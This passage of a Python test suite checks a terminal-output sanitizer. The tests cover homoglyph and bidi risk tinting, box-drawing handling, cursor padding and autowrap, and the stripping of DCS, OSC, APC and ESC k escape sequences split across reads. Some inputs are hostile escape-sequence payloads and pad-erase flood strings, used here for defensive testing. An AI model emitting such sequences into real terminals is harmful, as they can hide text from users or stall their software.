       'a tab is tagged (MARK_KEY, TAB_MARK, 0x09) in %s mode' % _tm)
    ok(any(t == '\t' for t, _k in _tr),
       'the tab run keeps its real \\t (copy-safe: the guide never alters what copies out) in %s' % _tm)
_toff, _ = S.cells_to_runs([_cl('a\tb')], [], 'detail', True, False)
ok(not _tabkeys(_toff), 'markings off: no tab-illustration runs')

# --- Show mode: render the real glyph but TINT it by risk class ----------------
# In show mode a non-ASCII glyph is shown as itself (not boxed/escaped), yet it is
# still tagged with its risk class so colour flags a homoglyph the eye cannot catch.
_sh_conf, _ = S.cells_to_runs([], [(chr(0x0430), ())], 'show', False, True)
ok(any(k == (S.MARK_KEY, 'confusable', 0x0430) for _t, k in _sh_conf),
   'show mode tags a homoglyph glyph with its confusable risk colour')
eq(''.join(t for t, _ in _sh_conf), chr(0x0430),
   'show mode still renders the actual glyph (tinted, not replaced by a box)')
_sh_cjk, _ = S.cells_to_runs([], [(chr(0x4E2D), ())], 'show', False, True)
ok(any(isinstance(k, tuple) and k[:2] == (S.MARK_KEY, 'nonascii') for _t, k in _sh_cjk),
   'show mode tags an honest foreign glyph with the milder non-ASCII colour')
_sh_ascii, _ = S.cells_to_runs([], [('a', ())], 'show', False, True)
# guard the all(): all() of an empty iterable is True, so without a non-empty check a
# dropped/empty run would pass vacuously (the sibling blocks guard with eq / any).
ok(_sh_ascii and all(not (isinstance(k, tuple) and k and k[0] == S.MARK_KEY)
                     for _t, k in _sh_ascii),
   'show mode leaves a plain ASCII char untagged (nothing to flag)')
eq(''.join(t for t, _ in _sh_ascii), 'a',
   'show mode still renders the plain ASCII glyph itself')
# markings off: the glyph is still tagged for hover/inspection, but its colour slot
# is None, so nothing is tinted (turning off risk colours really removes the tint).
_sh_off, _ = S.cells_to_runs([], [(chr(0x0430), ())], 'show', False, False)
_soff = [k for _t, k in _sh_off if isinstance(k, tuple) and k and k[0] == S.MARK_KEY]
ok(_soff and all(k[1] is None and k[2] == 0x0430 for k in _soff),
   'show mode with markings off tints nothing (codepoint tagged, no colour source)')

# --- Show mode is consistent with Box for no-glyph characters ------------------
# A character with no visible glyph (zero-width, bidi override, control) cannot be
# "shown", so Show falls back to the SAME box placeholder Box mode uses -- tinted by
# risk class -- rather than a bare '_'. Only a printable glyph is rendered as itself.
for _cp, _cls in ((0x200B, 'invisible'), (0x202E, 'bidi'), (0x009F, 'control')):
    _r, _ = S.cells_to_runs([], [(chr(_cp), ())], 'show', False, True)
    eq(''.join(t for t, _ in _r), S.BOX,
       'show draws a no-glyph char (U+%04X) as the box, like Box mode' % _cp)
    ok(any(k == (S.MARK_KEY, _cls, _cp) for _t, k in _r),
       'the show-mode box for U+%04X is tinted its risk class (%s)' % (_cp, _cls))
# the box for a no-glyph char is identical between Box and Show mode (consistency).
_box_r, _ = S.cells_to_runs([], [(chr(0x202E), ())], 'box', False, True)
eq(''.join(t for t, _ in _box_r), ''.join(t for t, _ in
   S.cells_to_runs([], [(chr(0x202E), ())], 'show', False, True)[0]),
   'a bidi override renders identically in Box and Show mode')
# a literal ASCII underscore is never turned into a box in either mode.
_us, _ = S.cells_to_runs([], [('_', ())], 'show', False, True)
eq(''.join(t for t, _ in _us), '_', 'a real ASCII underscore stays an underscore, not a box')

# --- structural (box-drawing / block elements) are benign, not a risk ----------
# The Unicode Box Drawing (U+2500..U+257F) and Block Elements (U+2580..U+259F)
# blocks are the borders/bars a curses program draws. They cannot pose as ASCII,
# hide or reorder, so is_structural marks them for the milder SHOW-mode treatment.
ok(S.is_structural(0x2500) and S.is_structural(0x257F),
   'the Box Drawing block is structural')
ok(S.is_structural(0x2580) and S.is_structural(0x2588) and S.is_structural(0x259F),
   'the Block Elements block is structural')
ok(not S.is_structural(0x24FF) and not S.is_structural(0x25A0),
   'the structural range is exactly U+2500..U+259F (its neighbours are not)')
ok(not S.is_structural(0x0430) and not S.is_structural(ord('a'))
   and not S.is_structural(0x4E2D) and not S.is_structural(0x25A1),
   'a homoglyph, plain ASCII, CJK, and the box PLACEHOLDER are not structural')
# marking_class is UNCHANGED: box-drawing still reports 'nonascii', so the display
# marking and the paste review keep agreeing (a benign glyph is still a non-ASCII
# byte). is_structural is only a SHOW-mode display refinement, not a reclassify.
eq(S.marking_class(0x2500), 'nonascii',
   'marking_class still reports box-drawing as nonascii (paste-review parity held)')

# SHOW mode renders a box-drawing glyph as its REAL glyph in the PROGRAM's own SGR
# (not a risk-class tint), while still tagging it with the source codepoint. Before,
# it wore the 'nonascii' purple like honest foreign text -- dishonest for a line.
_prog = tuple(sorted({'fg': 2, 'bg': None, 'bold': False}.items()))
_sh_box, _ = S.cells_to_runs([], [(chr(0x2500), _prog)], 'show', True, True)
eq(''.join(t for t, _ in _sh_box), chr(0x2500),
   'show mode renders the real box-drawing glyph (not a box placeholder)')
_bx_marks = [k for _t, k in _sh_box if isinstance(k, tuple) and k and k[0] == S.MARK_KEY]
ok(_bx_marks and all(k[1] == _prog and k[2] == 0x2500 for k in _bx_marks),
   'show mode: a box-drawing glyph carries the program SGR as its colour + its cp')
ok(not any(isinstance(k, tuple) and k[:2] == (S.MARK_KEY, 'nonascii') for _t, k in _sh_box),
   'show mode: a box-drawing glyph is NOT tinted the non-ASCII risk colour')
# a block element behaves identically for the tint (program-coloured, not nonascii).
# Guard the negative check with a non-empty mark assertion (like the box-drawing
# sibling above): a dropped/empty run would make the bare `not any(...)` pass vacuously.
_sh_blk, _ = S.cells_to_runs([], [(chr(0x2588), _prog)], 'show', True, True)
_blk_marks = [k for _t, k in _sh_blk if isinstance(k, tuple) and k and k[0] == S.MARK_KEY]
ok(_blk_marks and all(k[1] == _prog and k[2] == 0x2588 for k in _blk_marks),
   'show mode: a block element carries the program SGR as its colour + its cp')
ok(not any(isinstance(k, tuple) and k[:2] == (S.MARK_KEY, 'nonascii') for _t, k in _sh_blk),
   'show mode: a block element is program-coloured, not risk-tinted')
# with ANSI colours OFF (and markings on) a structural glyph is still TAGGED with its
# codepoint for inspection, but wears no colour (None) -- structural never invents a
# tint of its own; it only ever borrows the program's real SGR.
_sh_box_nc, _ = S.cells_to_runs([], [(chr(0x2500), _prog)], 'show', False, True)
_nc_marks = [k for _t, k in _sh_box_nc if isinstance(k, tuple) and k and k[0] == S.MARK_KEY]
ok(_nc_marks and all(k[1] is None and k[2] == 0x2500 for k in _nc_marks),
   'show mode + colours off: a box-drawing glyph is codepoint-tagged but uncoloured')
# honest foreign text (CJK) in show mode is STILL risk-tinted -- the carve-out must
# not flatten every non-ASCII glyph, only the structural blocks.
_sh_cjk2, _ = S.cells_to_runs([], [(chr(0x4E2D), _prog)], 'show', True, True)
ok(any(k == (S.MARK_KEY, 'nonascii', 0x4E2D) for _t, k in _sh_cjk2),
   'show mode: honest foreign text keeps its non-ASCII risk colour (not structural)')
# BOX mode is UNCHANGED: box-drawing is still neutralized and risk-coloured. The
# structural refinement is a SHOW-mode display choice; strict modes keep the
# ASCII-only guarantee and its risk tint.
_bx_box, _ = S.cells_to_runs([], [(chr(0x2500), _prog)], 'box', True, True)
eq(''.join(t for t, _ in _bx_box).count(S.BOX), 1,
   'box mode still neutralizes box-drawing to the box placeholder')
ok(any(k == (S.MARK_KEY, 'nonascii', 0x2500) for _t, k in _bx_box),
   'box mode: a box-drawing cell is still non-ASCII risk-coloured (strict unchanged)')
# U+2571 and U+2573 are box-drawing diagonals the Unicode confusables data maps to
# ASCII '/' and 'X': they CAN pose as ASCII, so they are NOT structural and keep their
# louder 'confusable' risk colour. "cannot pose as ASCII" is the whole predicate.
ok(not S.is_structural(0x2571) and not S.is_structural(0x2573),
   'the confusable box-drawing diagonals (U+2571 "/", U+2573 "X") are not structural')
eq(S.marking_class(0x2571), 'confusable', 'U+2571 stays a confusable homoglyph of "/"')
_sh_diag, _ = S.cells_to_runs([], [(chr(0x2571), _prog)], 'show', True, True)
ok(any(k == (S.MARK_KEY, 'confusable', 0x2571) for _t, k in _sh_diag),
   'show mode: a confusable box-drawing diagonal keeps its confusable tint, not program SGR')
# U+2572 (backslash-like) is NOT in the shipped Unicode confusables data (unlike
# U+2571 "/" and U+2573 "X"), so by the app's homoglyph authority it is not an ASCII
# look-alike: marking_class reports 'nonascii', and is_structural DEFERS to that same
# authority (it excludes exactly the confusables, no ad-hoc visual-similarity guesses),
# so U+2572 stays structural. is_structural must agree with marking_class about what
# "can pose as ASCII" is, or the two would contradict; flagging U+2572 belongs in the
# confusables dataset, not a hardcoded exception here.
ok(S.is_structural(0x2572) and S.marking_class(0x2572) == 'nonascii',
   'U+2572 is not a shipped confusable, so it stays structural (is_structural defers to the data)')

# --- deferred autowrap (VT last-column behaviour) + wrap flags -----------------
_wc, _wcells, _wcol, _ws, _ww, _rp6 = S.feed_line_edits([], 0, {}, 'abcd\n', 4)
eq(len(_wc), 1, 'exactly-width output + newline is one line, no spurious blank wrap')
eq(_ww, [False], 'a newline-terminated line is not flagged a wrap')
_wc2, _wcells2, _wcol2, _ws2, _ww2, _rp6 = S.feed_line_edits([], 0, {}, 'abcde', 4)
eq(len(_wc2), 1, 'the 5th char on a width-4 line wraps to a fresh row')
eq(_ww2, [True], 'the wrap is flagged so copy can join the rows')
eq([ch for ch, _ in _wcells2], ['e'], 'the wrapping char starts the new row')
_wc3, _wcells3, _wcol3, _ws3, _ww3, _rp6 = S.feed_line_edits([], 0, {}, 'abcd\rX', 4)
eq(len(_wc3), 0, 'a carriage return after the last column cancels the pending wrap')
eq(_wcells3[0][0], 'X', 'the CR returns to column 0 and overwrites, no new row')
# a cursor/erase CSI op likewise clears the pending wrap: at width 4 the erase
# after the last column leaves the cursor there, so X overwrites (abcX), not wraps
_wc4, _wcells4, _wcol4, _ws4, _ww4, _rp6 = S.feed_line_edits([], 0, {}, 'abcd\x1b[KX', 4)
eq(len(_wc4), 0, 'an erase op after the last column cancels the pending wrap')
eq([ch for ch, _ in _wcells4], ['a', 'b', 'c', 'X'],
   'the erase clears the pending wrap so X overwrites the last cell (abcX)')
# a width-filled line ended by the bracketed-paste marker (bash prompt order) is
# still a soft autowrap -- the prompt continues on the next row, so copy must
# rejoin. Marking it a hard break inserted a '\n' the byte stream never had.
_wc5, _wcells5, _wcol5, _ws5, _ww5, _rp6 = S.feed_line_edits([], 0, {}, 'abcd\x1b[?2004h$ ', 4)
eq(len(_wc5), 1, 'the filled line is completed when the prompt marker follows')
eq(_ww5, [True], 'a width-filled line + prompt marker is flagged a soft wrap (copy rejoins)')
# but a PARTIAL line ended by the marker is a real break, not a wrap
_wc6, _wcells6, _wcol6, _ws6, _ww6, _rp6 = S.feed_line_edits([], 0, {}, 'ab\x1b[?2004h$ ', 4)
eq(_ww6, [False], 'a partial line + prompt marker is not flagged a wrap')
# no-final-newline marker: an un-terminated line before a bash prompt gets ONE internal
# marker cell appended (NOT inline text -- unforgeable + copy-safe, drives the left gutter);
# a newline-terminated line does not (nothing swallowed).
_nm1 = S.feed_line_edits([], 0, {}, 'output-no-nl' + S.PROMPT_START + '$ ', 80)[0]
eq(_nm1[0][-1], S._NO_NEWLINE_MARK,
   'an un-terminated line before a prompt gets the internal no-newline marker cell')
eq(_nm1[0][-1][1], S._NO_NEWLINE_STATE,
   'the marker cell carries the internal non-SGR state key (a program cannot forge it)')
eq(''.join(ch for ch, _ in _nm1[0][:-1]), 'output-no-nl',
   'the marker adds NO inline text -- the swallowed line is unchanged before it')
_nm2 = S.feed_line_edits([], 0, {}, 'output-with-nl\n' + S.PROMPT_START + '$ ', 80)[0]
eq(''.join(ch for ch, _ in _nm2[0]), 'output-with-nl',
   'a newline-terminated line is NOT marked (nothing was swallowed)')
ok(all(_k != S._NO_NEWLINE_STATE for _c, _k in _nm2[0]),
   'a terminated line carries no marker cell')
# CSI 1K erases from the start of the line up to (and including) the cursor: after
# 'abcde' move the cursor to column 2 (CSI 3G) then erase-to-BOL -> "   de".
_e1c, _e1cells, _e1col, _e1s, _e1w, _rp6 = S.feed_line_edits([], 0, {}, 'abcde\x1b[3G\x1b[1K', 80)
eq(''.join(ch for ch, _ in _e1cells), '   de',
   'CSI 1K (erase to beginning of line) blanks cells from BOL to the cursor')
# ECMA-48: erasure fills with the CURRENT SGR, not each cell's stale colour --
# after a colour is set then reset, 1K-erased cells carry the reset SGR, not the
# old colour (verified against a real terminal: erased cells take the default bg).
_red = S.feed_line_edits([], 0, {}, '\x1b[31mX')[1][0][1]
_reset = S.feed_line_edits([], 0, {}, '\x1b[31m\x1b[0mX')[1][0][1]
_k1sgr = S.feed_line_edits([], 0, {}, '\x1b[31mAB\x1b[0m\x1b[1K')[1]
ok(all(_k != _red for _ch, _k in _k1sgr),
   'CSI 1K erases with the current SGR, not the stale per-cell colour')
eq(_k1sgr[0][1], _reset, 'CSI 1K-erased blank carries the current (reset) SGR')
# SGR 39 / 49 reset the foreground / background to the terminal default (None)
_sgr = {'fg': 3, 'bg': 4}
S.parse_sgr('39', _sgr)
eq(_sgr['fg'], None, 'SGR 39 resets the foreground to default')
S.parse_sgr('49', _sgr)
eq(_sgr['bg'], None, 'SGR 49 resets the background to default')
S.parse_sgr('101', _sgr)
eq(_sgr['bg'], 9, 'SGR 100-107 selects a bright background colour (101 -> index 9)')

# --- cursor-forward pads blanks (a right-prompt jumps to the right edge) -------
# "\x1b[20C" from column 10 moves to column 30 (forward is RELATIVE), leaving a
# 20-blank GAP, not collapsing onto the last cell -- that was zsh's RPROMPT
# ([pts/N]) rendering inline after the prompt.
_pc, _pcells, _pcol, _ps, _pw, _rp6 = S.feed_line_edits([], 0, {}, '0123456789\x1b[20C[R]', 80)
_pline = ''.join(ch for ch, _ in _pcells)
eq(_pline, '0123456789' + ' ' * 20 + '[R]',
   'cursor-forward pads blanks so a right-prompt lands at its column, not inline')
eq(_pcol, 33, 'the cursor column tracks the padded position (10 + 20 + 3)')
# forward is still bounded by the width (no runaway padding)
_bc, _bcells, _bcol, _bs, _bw, _rp6 = S.feed_line_edits([], 0, {}, 'x\x1b[999C', 20)
eq(len(_bcells), 19, 'cursor-forward padding is clamped to the width (max_line-1)')
# absolute column (CSI G) pads the same way
_gc, _gcells, _gcol, _gs, _gw, _rp6 = S.feed_line_edits([], 0, {}, 'ab\x1b[6GZ', 80)
eq(''.join(ch for ch, _ in _gcells), 'ab   Z', 'CSI G pads to the absolute column')

# --- UNBOUNDED mode (max_line == 0) pads the SAME way (regression) -------------
# A forward/absolute column jump past the line end must blank-pad to the target,
# not glue the text onto the preceding cells. Pre-fix the unbounded branch
# clamped the column to len(cells), so the pad loop never ran and a right-prompt
# (ESC[43C) or an aligned write (ESC[20G) collapsed onto the prompt.
_uc, _ucells, _ucol, _us, _uw, _rp6 = S.feed_line_edits(
    [], 0, {}, 'user@host:~$ \x1b[43C[pts/11]', 0, 'full')
eq(''.join(ch for ch, _ in _ucells), 'user@host:~$ ' + ' ' * 43 + '[pts/11]',
   'CUF in unbounded mode pads blanks to the target column, not gluing (right-prompt)')
eq(_ucol, 64, 'unbounded CUF cursor lands at the padded column (13 + 43 + 8)')
_uga, _ugcells, _ugcol, _ugs, _ugw, _rp6 = S.feed_line_edits(
    [], 0, {}, 'user@host:~$ \x1b[20GXYZ', 0, 'full')
eq(''.join(ch for ch, _ in _ugcells), 'user@host:~$ ' + ' ' * 6 + 'XYZ',
   'CHA in unbounded mode pads to the absolute column, not gluing')
# DoS bound: a pathological huge column jump must NOT allocate an unbounded pad --
# the blank run is capped at _UNBOUNDED_MAX_COL (a naive pad-to-col would allocate
# ~1e6 cells here). ESC[999999C is 6 digits, so _safe_int accepts it; the cap, not
# _safe_int, is what holds the line.
_dc, _dcells, _dcol, _ds, _dw, _rp6 = S.feed_line_edits([], 0, {}, 'x\x1b[999999C', 0, 'full')
eq(len(_dcells), S._UNBOUNDED_MAX_COL,
   'unbounded CUF padding is capped at _UNBOUNDED_MAX_COL (no memory blowup)')
_dgc, _dgcells, _dgcol, _dgs, _dgw, _rp6 = S.feed_line_edits([], 0, {}, '\x1b[999999GZ', 0, 'full')
eq(len(_dgcells), S._UNBOUNDED_MAX_COL + 1,
   'unbounded CHA padding is capped at _UNBOUNDED_MAX_COL, then the char lands')

# --- WHOLE-CHUNK pad/erase work budget (#3) ------------------------------------
# The per-SEQUENCE cap above bounds ONE pad, but a pad-then-erase CYCLE
# ("\x1b[8192C\r\x1b[0K", or "...\x1b[2K") re-pads the same columns EVERY cycle --
# O(chunk x width) synchronous GUI-thread work (measured ~460x a plain chunk of equal
# size). _LINE_WORK_BUDGET caps CUMULATIVE bulk cell work per call: once spent, C/G pads
# clamp to the line length and K erases are skipped, so the flood cannot spin.
# CANARY: on the pre-fix code the trailing CUF pads all 500 blanks -> (col, len) == (501, 501).
_flood_seq = ('\x1b[8192C\r\x1b[0K' * 64) + ('\x1b[8192C\x1b[2K' * 64) + '\n\x1b[500Cx'
_fbc, _fbcells, _fbcol, _fbs, _fbw, _rp6 = S.feed_line_edits([], 0, {}, _flood_seq, 0, 'full')
eq((_fbcol, len(_fbcells)), (1, 1),
   'work budget: after a pad-erase flood spends the budget, a fresh-line CUF pads nothing (#3)')
ok(0 <= _fbcol <= len(_fbcells),
   'work budget: the clamp keeps the trim-to-cursor invariant col <= len(cells)')
# a NORMAL right-prompt (no flood) still pads fully -- the budget only bites a flood.
_nb = S.feed_line_edits([], 0, {}, '\x1b[40Cx', 0, 'full')
eq((_nb[2], len(_nb[1])), (41, 41),
   'work budget: an ordinary CUF pads fully (the budget only bounds a flood, not honest output)')

# --- split-across-reads escape carry (a long OSC title is the usual victim) ----
# A whole OSC title is stripped; split across two chunks, the tail must NOT leak.
eq(S.split_trailing_escape('X\x1b]2;a title\x07'), ('X\x1b]2;a title\x07', ''),
   'a COMPLETE OSC (BEL-terminated) is not held back')
eq(S.split_trailing_escape('X\x1b]2;a ti'), ('X', '\x1b]2;a ti'),
   'an INCOMPLETE OSC tail is split off to carry to the next chunk')
eq(S.split_trailing_escape('a\x1b[38;5'), ('a', '\x1b[38;5'),
   'an incomplete CSI (no final byte) is carried')
eq(S.split_trailing_escape('a\x1b[0m'), ('a\x1b[0m', ''),
   'a complete CSI (has its final byte) is not carried')
eq(S.split_trailing_escape('done\x1b'), ('done', '\x1b'), 'a lone trailing ESC is carried')
# an ESC NOT at the end (a control byte follows it) is not a trailing carry: the
# regex anchors with \Z, not $, so a trailing newline after a stray ESC is kept,
# never dropped (a real data-loss bug when $ matched before the final newline).
eq(S.split_trailing_escape('\x1b\n'), ('\x1b\n', ''),
   'ESC followed by a newline carries nothing and never drops the newline')
eq(S.split_trailing_escape('x\x1b\ny'), ('x\x1b\ny', ''),
   'an ESC mid-text (newline after) is not treated as a trailing escape')
eq(S.split_trailing_escape('no escapes here'), ('no escapes here', ''),
   'plain text carries nothing')
eq(S.split_trailing_escape('\x1b]2;' + 'x' * 5000)[1], '',
   'an over-cap unterminated OSC is NOT held (bounded), it is let through')
# end-to-end: feeding the split halves with the carry reconstitutes and strips it
_carry = ''
def _feed_split(chunk):
    global _carry
    _t = _carry + chunk
    _t, _carry = S.split_trailing_escape(_t)
    return S.render_output(_t, 'box')
_leak = _feed_split('\x1b]2;host:~ (cd ~) [pt') + _feed_split('s/11]\x07[u]% ')
eq(_leak, '[u]% ', 'a split OSC title leaks nothing across the read boundary')

# An OUT-OF-ORDER CSI (an intermediate byte 0x20-0x2F before the parameter bytes,
# e.g. "\x1b[ 1m") is malformed but a real VT state machine consumes it whole and
# shows nothing. The CSI arm accepts param/intermediate bytes in ANY order, so it
# no longer stops after "\x1b[ " and leaks the "1m" tail as literal display text.
eq(S.ANSI_RE.sub('', '\x1b[ 1mX'), 'X',
   'an out-of-order CSI (intermediate before param) is fully stripped, no "1m" leak')
eq(S.render_output('\x1b[ 1mX', 'box'), 'X',
   'render_output drops an out-of-order CSI, leaving only the trailing text')

# --- DCS/SOS/PM/APC string sequences: strip the whole BODY, not just the opener -
# ESC P (DCS), ESC X (SOS), ESC ^ (PM), ESC _ (APC) carry a string body to a
# BEL/ST terminator. Matching only the 2-byte opener would leak the body as text,
# so a cat'd DECRQSS/XTGETTCAP/Sixel/kitty-graphics payload would show its guts.
eq(S.render_output('before\x1bP$qm\x1b\\after', 'box'), 'beforeafter',
   'DCS DECRQSS body stripped (no "$qm" leak)')
eq(S.render_output('a\x1bP+q544e\x1b\\b', 'box'), 'ab', 'DCS XTGETTCAP body stripped')
eq(S.render_output('a\x1bPq#0;2;0;0;0#0~~\x1b\\b', 'box'), 'ab', 'DCS Sixel body stripped')
eq(S.render_output('a\x1bXstart of string\x1b\\b', 'box'), 'ab', 'SOS body stripped')
eq(S.render_output('a\x1b^privmsg\x1b\\b', 'box'), 'ab', 'PM body stripped')
eq(S.render_output('a\x1b_Gf=100;payload\x1b\\b', 'box'), 'ab', 'APC kitty-graphics body stripped')
eq(S.render_output('x\x1bPbody\x1b\\y', 'box'), 'xy', 'DCS (ST-terminated) stripped')
# BEL does NOT terminate a DCS/SOS/PM/APC (only OSC): a BEL is body, so a string
# sequence continues past it to its ST -- else its continuation leaks as text.
eq(S.render_output('\x1bPsecret\x07LEAK\x1b\\after', 'box'), 'after',
   'a BEL inside a DCS is body, not a terminator (no "LEAK")')
eq(S.render_output('a\x1b]0;title\x07b', 'box'), 'ab', 'OSC still terminates on BEL')
# an unterminated DCS swallows to end-of-input (no ST ever arrives)
eq(S.render_output('keep\x1bPneverending tail', 'box'), 'keep',
   'an unterminated DCS swallows the rest of the chunk')
# --- ESC k: the GNU Screen / tmux window-title escape, a DCS-class string sequence.
# reviewdrain-VERIFIED leak: ESC k was NOT a recognized introducer, so the generic
# 2-byte-escape arm stripped only "ESC k" and the title BODY rendered as literal text
# -- an UNMARKED, UNBOUNDED ASCII leak PAST the OSC-title guard. Its body must be
# stripped like any DCS body (ST-terminated, BEL is body, unterminated -> swallowed).
eq(S.render_output('a\x1bkSECRET\x1b\\b', 'detail'), 'ab',
   'ESC k title body stripped in detail mode (the reviewed live leak: no "SECRET")')
eq(S.render_output('a\x1bkSECRET\x1b\\b', 'box'), 'ab', 'ESC k title body stripped in box mode')
eq(S.render_output('x\x1bkwindow name\x1b\\y', 'box'), 'xy', 'ESC k (ST-terminated) stripped')
eq(S.render_output('\x1bksecret\x07LEAK\x1b\\after', 'box'), 'after',
   'a BEL inside ESC k is body, not a terminator (no "LEAK") -- DCS-class')
eq(S.render_output('keep\x1bkneverending title', 'box'), 'keep',
   'an unterminated ESC k swallows the rest of the chunk (no unbounded leak)')
# a DCS/APC split across two reads must carry its tail, not leak it
eq(S.split_trailing_escape('log\x1bP$q'), ('log', '\x1bP$q'), 'an incomplete DCS tail is carried')
eq(S.split_trailing_escape('log\x1b_Gf=1'), ('log', '\x1b_Gf=1'), 'an incomplete APC tail is carried')
eq(S.split_trailing_escape('log\x1bP$qm\x1b\\'), ('log\x1bP$qm\x1b\\', ''),
   'a COMPLETE DCS (ST-terminated) is not held back')
eq(S.split_trailing_escape('log\x1bkwin ti'), ('log', '\x1bkwin ti'),
   'an incomplete ESC k title tail is carried, not leaked')
# has_bell: a DCS/OSC-terminating BEL is not a bell; a standalone BEL is
ok(not S.has_bell('\x1bPabc\x07'), 'a DCS-internal BEL is not a standalone bell')
ok(not S.has_bell('\x1b]2;t\x07'), 'an OSC-terminating BEL is not a standalone bell')

# --- feed_chunk_carry: an over-long, chunk-split string sequence never leaks ---
# The core "cat anything safely" guarantee must hold for a sequence of ANY length
# even when it splits across read() chunks -- a large Sixel image is the worst
# case. Past the carry cap the feed switches to a discard state (O(1) memory).
def _fcc(chunks):
    carry, drop, out = '', '', ''
    for _c in chunks:
        _t, carry, drop, _ = S.feed_chunk_carry(_c, carry, drop)
        out += S.render_output(_t, 'box')
    return out, carry, drop
eq(_fcc(['\x1bP' + 'A' * 5000, 'B' * 30 + '\x1b\\AFTER'])[0], 'AFTER',
   'a >cap DCS split across reads is fully stripped, its continuation not leaked')
eq(_fcc(['\x1b]2;' + 'x' * 5000, 'y' * 20 + '\x07TAIL'])[0], 'TAIL',
   'a >cap OSC split across reads is fully stripped (not the old bounded leak)')
eq(_fcc(['\x1bP' + 'A' * 5000, 'B' * 10 + '\x1b', '\\DONE'])[0], 'DONE',
   'an ST terminator itself split across the boundary is still recognised')
eq(_fcc(['\x1bk' + 'A' * 5000, 'B' * 30 + '\x1b\\AFTER'])[0], 'AFTER',
   'a >cap ESC k title split across reads is fully stripped, its continuation not leaked')
eq(_fcc(['a\x1bkwin ti', 'tle\x1b\\b'])[0], 'ab', 'a short split ESC k leaks nothing')
_mc = _fcc(['\x1bP' + 'A' * 5000] + ['A' * 4000] * 3 + ['tail\x1b\\OK'])
eq((_mc[0], _mc[2]), ('OK', ''), 'a discard spanning many chunks resumes after the ST')
# NON-string sequences (CSI, generic ESC) past the cap must discard too, not only
# string sequences -- "a real program never emits a 4 KiB CSI" is false for hostile
# output, and letting it through leaked the continuation as literal text.
eq(_fcc(['\x1b[' + '9' * 5000, '38;5;2mAFTER'])[0], 'AFTER',
   'a >cap CSI split across reads is fully stripped, its continuation not leaked')
eq(_fcc(['\x1b' + '(' * 5000, 'BAFTER'])[0], 'AFTER',
   'a >cap generic ESC (ESC + intermediates) split across reads is fully stripped')
# short split escapes still round-trip through feed_chunk_carry (regression)
eq(_fcc(['pre\x1b]2;a ti', 'tle\x07post'])[0], 'prepost', 'a short split OSC leaks nothing')
eq(_fcc(['a\x1b[38;5', ';2mb'])[0], 'ab', 'a short split CSI leaks nothing')
# feed_chunk_carry is robust at its parameter edges: a lone trailing ESC with cap<=0 (matched
# group len 1) is HELD AS CARRY, not guessed -- one byte can never be a DoS, and its introducer
# has not arrived, so guessing a discard TYPE now would mis-classify a real CSI/OSC as
# generic-ESC and leak its body as literal text (ai-review, PR #150). Shipped call sites use
# cap=4096; this guards the edge.
eq(S.feed_chunk_carry('hello\x1b', '', '', 0, cap=0), ('hello', '\x1b', '', 0),
   'feed_chunk_carry: a lone trailing ESC at cap<=0 is held as carry, never crashes')
# the leak the hold prevents: a CSI split as lone-ESC | body under cap=0 must NOT leak '31m'.
_le0, _lc0, _ld0, _ = S.feed_chunk_carry('hi\x1b', '', '', 0, cap=0)
_le1, _lc1, _ld1, _ = S.feed_chunk_carry('[31mDANGER\x1b[0m ok', _lc0, _ld0, 0, cap=0)
# Assert the RAW reassembled output, NOT an ANSI_RE.sub of it: feed_chunk_carry passes a
# COMPLETE escape through for render_output to strip later, so the correct output keeps the
# intact '\x1b[31m'. Stripping ANSI before comparing would let a genuine leak of the raw
# escape pass; the raw compare fails on ANY leak -- a lost ESC ('[31m'/'31m' as literal text),
# a dropped body, or extra bytes -- proving the lone-ESC carry is rejoined to its body.
eq(_le0 + _le1, 'hi\x1b[31mDANGER\x1b[0m ok',
   'feed_chunk_carry: a lone-ESC|CSI-body split at cap=0 rejoins the intact SGR, no 31m leak')
# offload #4: SS2/SS3 (ESC N / ESC O) awaiting their ONE shifted byte are the 2-byte twin of the
# lone-ESC hold: at cap<=0 they must be HELD, not discarded, or the discard eats the next chunk's
# first graphic byte as the shifted glyph. chunk 1 ends in ESC N/O; chunk 2's 'X' must survive.
for _ss_intro, _ss_name in (('N', 'SS2'), ('O', 'SS3')):
    _s0, _sc0, _sd0, _ = S.feed_chunk_carry('hi\x1b' + _ss_intro, '', '', 0, cap=0)
    eq((_sc0, _sd0), ('\x1b' + _ss_intro, ''),
       'feed_chunk_carry: a trailing %s (ESC %s) at cap<=0 is held as carry, not discarded'
       % (_ss_name, _ss_intro))
    _s1, _sc1, _sd1, _ = S.feed_chunk_carry('Xrest', _sc0, _sd0, 0, cap=0)
    eq(_s0 + _s1, 'hi\x1b' + _ss_intro + 'Xrest',
       'feed_chunk_carry: an %s|shifted-byte split at cap=0 keeps the byte (no eat/leak)'
       % _ss_name)
# an over-cap OSC INTERRUPTED by a nested string introducer: the over-cap discard state
# must end the OSC at the interrupting ESC (ANSI_RE: OSC body is [^\x07\x1b]*) and re-parse
# the nested APC under its own grammar (BEL is body), not misread the APC body's BEL as the
# OSC terminator and leak the tail. chunk 1 exceeds the 4096 cap so the discard path engages.
_osc_nest = '\x1b]0;' + 'A' * 5000 + '\x1b_' + 'SECRET' + '\x07' + 'VISIBLE'
eq(_fcc([_osc_nest[:4600], _osc_nest[4600:]])[0], S.render_output(_osc_nest, 'box'),
   'over-cap OSC + nested introducer matches one-shot (no BEL-misattribution leak)')
ok('VISIBLE' not in _fcc([_osc_nest[:4600], _osc_nest[4600:]])[0],
   'over-cap OSC + nested APC: the tail after the nested BEL is suppressed, not leaked')
# an over-cap OUT-OF-ORDER CSI (a param byte AFTER an intermediate, valid per ANSI_RE's
# any-order [ -?] body) is discarded whole, not leaked as "1m" text on a chunk split.
_csi_oo = '\x1b[' + '2' * 5000 + ' 1m' + 'AFTER'
eq(_fcc([_csi_oo[:4600], _csi_oo[4600:]])[0], 'AFTER',
   'over-cap out-of-order CSI is stripped whole (any-order param/intermediate), not leaked')
ok(S.has_bell('ding\x07'), 'a standalone BEL is a bell')

# #4 (DoS): a held escape that only GROWS (a child byte-pacing a near-cap sequence) took
# O(carry) per byte because feed_chunk_carry re-scanned the whole accumulated carry with
# _TRAILING_ESCAPE every call. The fast path (_carry_still_open) decides by LENGTH when the
# new bytes only continue the held escape body, skipping the O(len) re-match. It must be
# BYTE-FOR-BYTE identical to the regex fallback across OSC/DCS/CSI ramps, terminators,
# over-cap discard, and interrupters. Compare the fast path against the regex path (forced by
# stubbing _carry_still_open to always defer).
def _fcc4(chunks, cap=4096, fast=True):
    _orig = S._carry_still_open
    if not fast:
        S._carry_still_open = lambda *_a: False
    try:
        _carry, _drop, _dropped, _out = '', '', 0, []
        for _c in chunks:
